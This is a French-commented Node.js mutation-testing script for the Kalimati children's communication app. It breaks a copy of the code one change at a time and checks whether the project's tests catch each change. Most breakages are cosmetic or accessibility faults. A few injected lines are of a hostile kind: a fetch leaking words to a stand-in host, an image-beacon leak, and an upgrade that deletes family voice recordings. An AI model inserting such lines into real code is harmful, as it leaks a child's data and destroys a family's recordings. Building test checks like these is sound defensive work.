#!/usr/bin/env node
// casser-expres.mjs — casser Kalimati exprès, une chose à la fois, dans une COPIE, pour voir si « npm test » le remarque.
// Un contrôle qui reste vert quand on casse ce qu'il protège ne protège rien.
//
// Usage :
//   cp -r <dossier du code> /tmp/copie-kalimati
//   node casser-expres.mjs /tmp/copie-kalimati --copie
//   Options : --liste (montre les casses, ne touche à rien) · --seulement 1,3,9b · --sans-depart (ne rejoue pas la copie intacte)
//             --a-la-fois 6 (contrôles lancés ensemble) · --resultat /tmp/casses.json
//
// Sécurités :
//   - le dossier est obligatoire ; un dossier git relié au dépôt Kalimati est refusé, sauf avec --copie (« oui, c'est bien une copie ») ;
//   - chaque fichier touché est gardé avant, remis après, puis comparé à l'octet près ; Ctrl+C remet aussi tout en place ;
//   - aucun envoi git, aucun réseau, aucun navigateur, aucune installation. Seuls les contrôles de la ligne « test » de package.json tournent.
//
// Lecture du résultat :
//   ATTRAPÉE    au moins un contrôle devient rouge, et le reste quand il est relancé seul.
//   PASSE       tous les contrôles restent verts : personne ne l'aurait vu avant les navigateurs, ou avant la famille.
//   PAS ESSAYÉE l'endroit à casser n'existe plus dans le code : mettre la casse à jour. Jamais compté comme attrapé.
import { spawn, spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';

// ---------- Les casses ----------
// Chacune : n° · ce qu'on casse · ce que l'enfant subirait · comment. « b » = la même faute, écrite autrement.
const DESSUS = '\n/* CASSE EXPRÈS */\n';
const CASSES = [
  { n: '1', quoi: 'Un rouge sur le mot des cartes', o: 'css/lot-l-cartes.css', faire: (c) => c.ajouter('css/lot-l-cartes.css', '.card > .label { color: #C62828; }') },
  { n: '2', quoi: 'Une phrase française écrite en dur au-dessus de la grille de Parler (visible en darija)', o: 'modules/views.js',
    faire: (c) => c.remplacer('modules/views.js', "h('h2', { class: 'talk-board-title' }, boardTitle),", "h('h2', { class: 'talk-board-title' }, boardTitle), h('p', { class: 'note' }, 'Choisis ton goûter et montre-le à maman'),") },
  { n: '2b', quoi: 'La même faute avec des mots courts, sans accent ni majuscule (« dis bonjour »)', o: 'modules/views.js',
    faire: (c) => c.remplacer('modules/views.js', "h('h2', { class: 'talk-board-title' }, boardTitle),", "h('h2', { class: 'talk-board-title' }, boardTitle), h('p', { class: 'note' }, 'dis bonjour'),") },
  { n: '3', quoi: 'Toilettes, Pause et Aide : 30 points de haut au lieu de 56', o: 'css/lot-l-coque.css',
    faire: (c) => c.remplacer('css/lot-l-coque.css', '  height: 56px;\n  min-height: 56px;\n  padding: 0 6px;', '  height: 30px;\n  min-height: 30px;\n  padding: 0 6px;') },
  { n: '4', quoi: 'Le mot des cartes écrit en 12 points', o: 'css/lot-l-cartes.css',
    faire: (c) => c.remplacer('css/lot-l-cartes.css', '  font-size: clamp(15px, 3.6vw, 22px);\n  line-height: 1.12;', '  font-size: 12px;\n  line-height: 1.12;') },
  { n: '5', quoi: 'Un dégradé sur les cartes en thème Doux, dans une feuille du dossier css/', o: 'css/lot-l-cartes.css',
    faire: (c) => c.ajouter('css/lot-l-cartes.css', ':root[data-theme="doux"] .card { background: linear-gradient(#F4F1EA, #E0D8C8); }') },
  { n: '5b', quoi: 'Le même dégradé, écrit dans le bloc Doux de style.css', o: 'style.css',
    faire: (c) => c.remplacer('style.css', '--bg: #F4F1EA;', '--bg: #F4F1EA; background-image: linear-gradient(#F4F1EA, #E0D8C8);', { premier: true }) },
  { n: '5c', quoi: 'Le même dégradé dans css/, avec les couleurs de la charte (var), donc sans couleur nouvelle', o: 'css/lot-l-cartes.css',
    faire: (c) => c.ajouter('css/lot-l-cartes.css', ':root[data-theme="doux"] .card { background: linear-gradient(var(--surface), var(--surface-high)); }') },
  { n: '6', quoi: 'Les dessins des cartes bougent sans fin', o: 'css/lot-i-accueil-parler.css',
    faire: (c) => c.ajouter('css/lot-i-accueil-parler.css', '.grid .card .visual { animation: st-float 3.2s ease-in-out infinite; }') },
  { n: '7', quoi: '« Pause » de l’enfant caché par une règle de style', o: 'css/lot-l-coque.css', faire: (c) => c.ajouter('css/lot-l-coque.css', 'body:not(.parent) #kid-pause { display: none; }') },
  { n: '7b', quoi: '« Pause » retiré des trois raccourcis de départ', o: 'modules/kid-requests.js',
    faire: (c) => c.remplacer('modules/kid-requests.js', "const DEFAULT_CHOICES = ['toilets', 'pause', 'aide'];", "const DEFAULT_CHOICES = ['toilets', 'boire', 'aide'];") },
  { n: '8', quoi: 'Le bouton ▶ envoie une demande à un site inconnu (fetch)', o: 'modules/strip-controller.js',
    faire: (c) => c.remplacer('modules/strip-controller.js', "$('#btn-play').onclick = async () => {", "$('#btn-play').onclick = async () => { fetch('https://exemple.invalid/mots?n=1').catch(() => {});") },
  { n: '8b', quoi: 'La même fuite par l’adresse d’une image, vers un site que la CSP permet', o: 'modules/strip-controller.js',
    faire: (c) => c.remplacer('modules/strip-controller.js', "$('#btn-play').onclick = async () => {", "$('#btn-play').onclick = async () => { if (globalThis.Image) new Image().src = 'https://upload.wikimedia.org/x.png?mots=1';") },
  { n: '9', quoi: 'Un son accepté remplacé par un autre (« طواليط » dit « نشرب »), empreintes refaites', o: 'voix/dr',
    faire: (c) => { c.copier('voix/dr/c-actions-boire.mp3', 'voix/dr/c-besoins-toilettes.mp3'); c.garder('voix/index.json'); c.outil('tools/empreintes-voix.mjs'); } },
  { n: '9b', quoi: 'La même chose pour un son des jeux jamais mis sur la liste acceptée (« مزيان بزاف! »)', o: 'voix/dr',
    faire: (c) => { c.copier('voix/dr/c-actions-boire.mp3', 'voix/dr/dit-0d1f450e.mp3'); c.garder('voix/index.json'); c.outil('tools/empreintes-voix.mjs'); } },
  { n: '10', quoi: 'Le bouton Toilettes enlevé de la page', o: 'index.html', faire: (c) => c.remplacer('index.html', /\s*<button type="button" id="toilet"[\s\S]*?<\/button>/, '') },
  { n: '10b', quoi: 'Le bouton Toilettes caché à l’enfant par une règle de style', o: 'css/lot-l-coque.css',
    faire: (c) => c.ajouter('css/lot-l-coque.css', 'body:not(.parent) .util-rail #toilet { display: none; }') },
  { n: '11', quoi: 'Des cartes presque carrées : arrondi de 5 points, hors des arrondis de la charte', o: 'css/lot-l-cartes.css',
    faire: (c) => c.ajouter('css/lot-l-cartes.css', '.talk > .board-scroll > .grid .card { border-radius: 5px; }') },
  { n: '12', quoi: 'Les cartes ne gardent plus leur place dans la grille', o: 'modules/views.js',
    faire: (c) => c.remplacer('modules/views.js', "        el.style.gridRow = String(card.gridRow);\n        el.style.gridColumn = String(card.gridCol);\n", '') },
  { n: '12b', quoi: 'La même chose, par une règle de style', o: 'css/lot-l-cartes.css',
    faire: (c) => c.ajouter('css/lot-l-cartes.css', '.talk .grid .card { grid-row: auto !important; grid-column: auto !important; }') },
  { n: '13', quoi: 'Un son « لا » quand l’enfant se trompe d’image dans un jeu', o: 'modules/widgets.js',
    faire: (c) => c.remplacer('modules/widgets.js', "      if (!errless || errless.protected === false) erred = true;\n", "      if (!errless || errless.protected === false) erred = true;\n      if (globalThis.Audio) new Audio('./voix/dr/c-base-non.mp3').play()?.catch?.(() => {});\n") },
  { n: '13b', quoi: 'Le même « لا » après une erreur, dit par la fonction ordinaire de la voix', o: 'modules/widgets.js',
    faire: (c) => c.remplacer('modules/widgets.js', "      if (!errless || errless.protected === false) erred = true;\n", "      if (!errless || errless.protected === false) erred = true;\n      speak('لا', { lang: 'ar' });\n") },
  { n: '14', quoi: 'Une mise à jour efface les voix enregistrées par la famille', o: 'db.js',
    faire: (c) => c.remplacer('db.js', "  // v13 : séances de mesure (Lot 5).", "  if (oldVersion > 0 && db.objectStoreNames.contains('recordings')) { db.deleteObjectStore('recordings'); db.createObjectStore('recordings', { keyPath: 'id' }).createIndex('key', 'key'); }\n  // v13 : séances de mesure (Lot 5).") },
  { n: '15', quoi: 'Le dessin des toilettes remplacé par une fourmi', o: 'assets/mulberry', faire: (c) => c.copier('assets/mulberry/ant.svg', 'assets/mulberry/toilet.svg') },
  { n: '16', quoi: 'Une marge à gauche en dur sur le mot des cartes (faux en arabe)', o: 'css/lot-l-cartes.css', faire: (c) => c.ajouter('css/lot-l-cartes.css', '.card > .label { margin-left: 14px; text-align: left; }') },
];

// ---------- Ligne de commande ----------
const args = process.argv.slice(2);
const option = (nom) => { const i = args.indexOf(nom); return i >= 0 ? args[i + 1] : null; };
const AVEC_VALEUR = new Set(['--seulement', '--a-la-fois', '--resultat', '--avec']);
const dossier = args.find((a, i) => !a.startsWith('--') && !AVEC_VALEUR.has(args[i - 1]));
const refuser = (pourquoi) => { console.error(`REFUSÉ : ${pourquoi}`); process.exit(2); };
if (args.includes('--liste')) { for (const x of CASSES) console.log(`${x.n.padEnd(4)}${x.quoi}  [${x.o}]`); process.exit(0); }
if (!dossier) refuser('donner le chemin d’une COPIE de Kalimati. Exemple : node casser-expres.mjs /tmp/copie-kalimati --copie');
const ROOT = path.resolve(dossier);
if (!fs.existsSync(path.join(ROOT, 'package.json')) || JSON.parse(fs.readFileSync(path.join(ROOT, 'package.json'), 'utf8')).name !== 'kalimati') refuser(`${ROOT} n’est pas le dossier de Kalimati.`);
const reglagesGit = spawnSync('git', ['-C', ROOT, 'config', '--get-regexp', '^remote\\..*\\.url$'], { encoding: 'utf8' });
if (/kalimati/i.test(reglagesGit.stdout || '') && !args.includes('--copie')) refuser(`${ROOT} est relié au dépôt Kalimati. Faire une copie (cp -r), puis relancer sur la copie avec --copie.`);

// ---------- Garder, casser, remettre ----------
const gardes = new Map(); // fichier → octets d'avant
const lien = (f) => path.join(ROOT, f);
const garder = (f) => { if (!gardes.has(f)) gardes.set(f, fs.readFileSync(lien(f))); };
const outils = {
  garder,
  ajouter(f, texte) { garder(f); fs.appendFileSync(lien(f), DESSUS + texte + '\n'); },
  remplacer(f, avant, apres, { premier = false } = {}) {
    const texte = fs.readFileSync(lien(f), 'utf8');
    const fois = avant instanceof RegExp ? (texte.match(new RegExp(avant.source, 'g')) || []).length : texte.split(avant).length - 1;
    if (!fois) throw new Error(`endroit introuvable dans ${f}`);
    if (fois > 1 && !premier) throw new Error(`endroit trouvé ${fois} fois dans ${f}`);
    garder(f); fs.writeFileSync(lien(f), texte.replace(avant, () => apres));
  },
  copier(de, vers) {
    for (const f of [de, vers]) if (!fs.existsSync(lien(f))) throw new Error(`${f} n’existe plus`);
    garder(vers); fs.copyFileSync(lien(de), lien(vers));
  },
  outil(f) { const r = spawnSync(process.execPath, [f], { cwd: ROOT, encoding: 'utf8' }); if (r.status) throw new Error(`${f} : ${r.stderr.slice(0, 200)}`); },
};
const empreinte = (octets) => createHash('sha256').update(octets).digest('hex');
function remettre() {
  for (const [f, octets] of gardes) {
    fs.writeFileSync(lien(f), octets);
    if (empreinte(fs.readFileSync(lien(f))) !== empreinte(octets)) throw new Error(`${f} n’est pas revenu comme avant : jeter cette copie`);
  }
  gardes.clear();
}
for (const signal of ['SIGINT', 'SIGTERM']) process.on(signal, () => { remettre(); process.exit(130); });
process.on('exit', () => { if (gardes.size) remettre(); });

// ---------- Lancer les contrôles ----------
// --avec <un contrôle> : essayer un seul contrôle, celui donné, à la place des 167 (il reçoit le dossier de la copie).
const CONTROLES = option('--avec') ? [[path.resolve(option('--avec')), ROOT]] : JSON.parse(fs.readFileSync(lien('package.json'), 'utf8')).scripts.test.split('&&').map((c) => c.trim().split(/\s+/).slice(1));
const A_LA_FOIS = Math.max(1, Number(option('--a-la-fois')) || 6);
const premiereErreur = (texte) => (texte.split('\n').find((l) => /AssertionError|^(?:\w*Error)\b|✗|❌|ROUGE|échec/i.test(l)) || texte.trim().split('\n').at(-1) || '').trim().slice(0, 260);
const lancer = (args_) => new Promise((ok) => {
  const p = spawn(process.execPath, args_, { cwd: ROOT }); let sortie = '';
  p.stdout.on('data', (d) => { sortie += d; }); p.stderr.on('data', (d) => { sortie += d; });
  const tropLong = setTimeout(() => p.kill('SIGKILL'), 240000);
  p.on('close', (code) => { clearTimeout(tropLong); ok({ args: args_, controle: args_[0].replace('tools/', ''), rouge: code !== 0, erreur: code !== 0 ? premiereErreur(sortie) : '' }); });
});
async function tous() {
  const file = [...CONTROLES]; const rouges = [];
  await Promise.all(Array.from({ length: A_LA_FOIS }, async () => { while (file.length) { const r = await lancer(file.shift()); if (r.rouge) rouges.push(r); } }));
  // Un rouge ne compte que s'il reste rouge quand le contrôle est lancé seul : plusieurs contrôles mesurent un temps et se gênent entre eux.
  const surs = []; const fragiles = [];
  for (const r of rouges) { const seul = await lancer(r.args); (seul.rouge ? surs : fragiles).push(seul.rouge ? seul : r); }
  return { surs, fragiles };
}

// ---------- Le travail ----------
const choix = option('--seulement')?.split(',').map((x) => x.trim());
const aFaire = CASSES.filter((x) => !choix || choix.includes(x.n));
const resultat = { dossier: ROOT, controles: CONTROLES.length, casses: [] };
const sauver = () => { if (option('--resultat')) fs.writeFileSync(option('--resultat'), JSON.stringify(resultat, null, 1)); };
if (!args.includes('--sans-depart')) {
  const depart = await tous();
  resultat.depart = depart; sauver();
  if (depart.surs.length) refuser(`la copie intacte est déjà rouge : ${depart.surs.map((r) => r.controle).join(', ')}. Rien n’a été cassé.`);
  console.log(`Copie intacte : ${CONTROLES.length} contrôles, tous verts.`);
}
for (const casse of aFaire) {
  const debut = Date.now(); const ligne = { n: casse.n, quoi: casse.quoi, ou: casse.o }; resultat.casses.push(ligne);
  try { casse.faire(outils); } catch (e) { remettre(); ligne.verdict = 'PAS ESSAYÉE'; ligne.raison = e.message; }
  if (!ligne.verdict) {
    // Un programme cassé qui ne se lit plus serait attrapé pour une mauvaise raison.
    const illisibles = [...gardes.keys()].filter((f) => f.endsWith('.js') && spawnSync(process.execPath, ['--check', lien(f)]).status);
    if (illisibles.length) { ligne.verdict = 'PAS ESSAYÉE'; ligne.raison = `${illisibles} ne se lit plus : la casse est mal écrite`; } else {
      const { surs, fragiles } = await tous();
      ligne.verdict = surs.length ? 'ATTRAPÉE' : 'PASSE';
      ligne.par = surs; ligne.fragiles = fragiles.map((r) => r.controle);
    }
    remettre();
  }
  ligne.secondes = Math.round((Date.now() - debut) / 1000); sauver();
  console.log(`${casse.n.padEnd(4)}${ligne.verdict.padEnd(12)}${casse.quoi}${ligne.raison ? ` — ${ligne.raison}` : ''}`);
  for (const r of ligne.par || []) console.log(`      ${r.controle} : ${r.erreur}`);
  if (ligne.fragiles?.length) console.log(`      (rouges ensemble, verts seuls, pas comptés : ${ligne.fragiles.join(', ')})`);
}
const compte = (v) => resultat.casses.filter((x) => x.verdict === v).length;
console.log(`\n${compte('ATTRAPÉE')} attrapées, ${compte('PASSE')} passées sans être vues, ${compte('PAS ESSAYÉE')} pas essayées. La copie est remise comme avant.`);
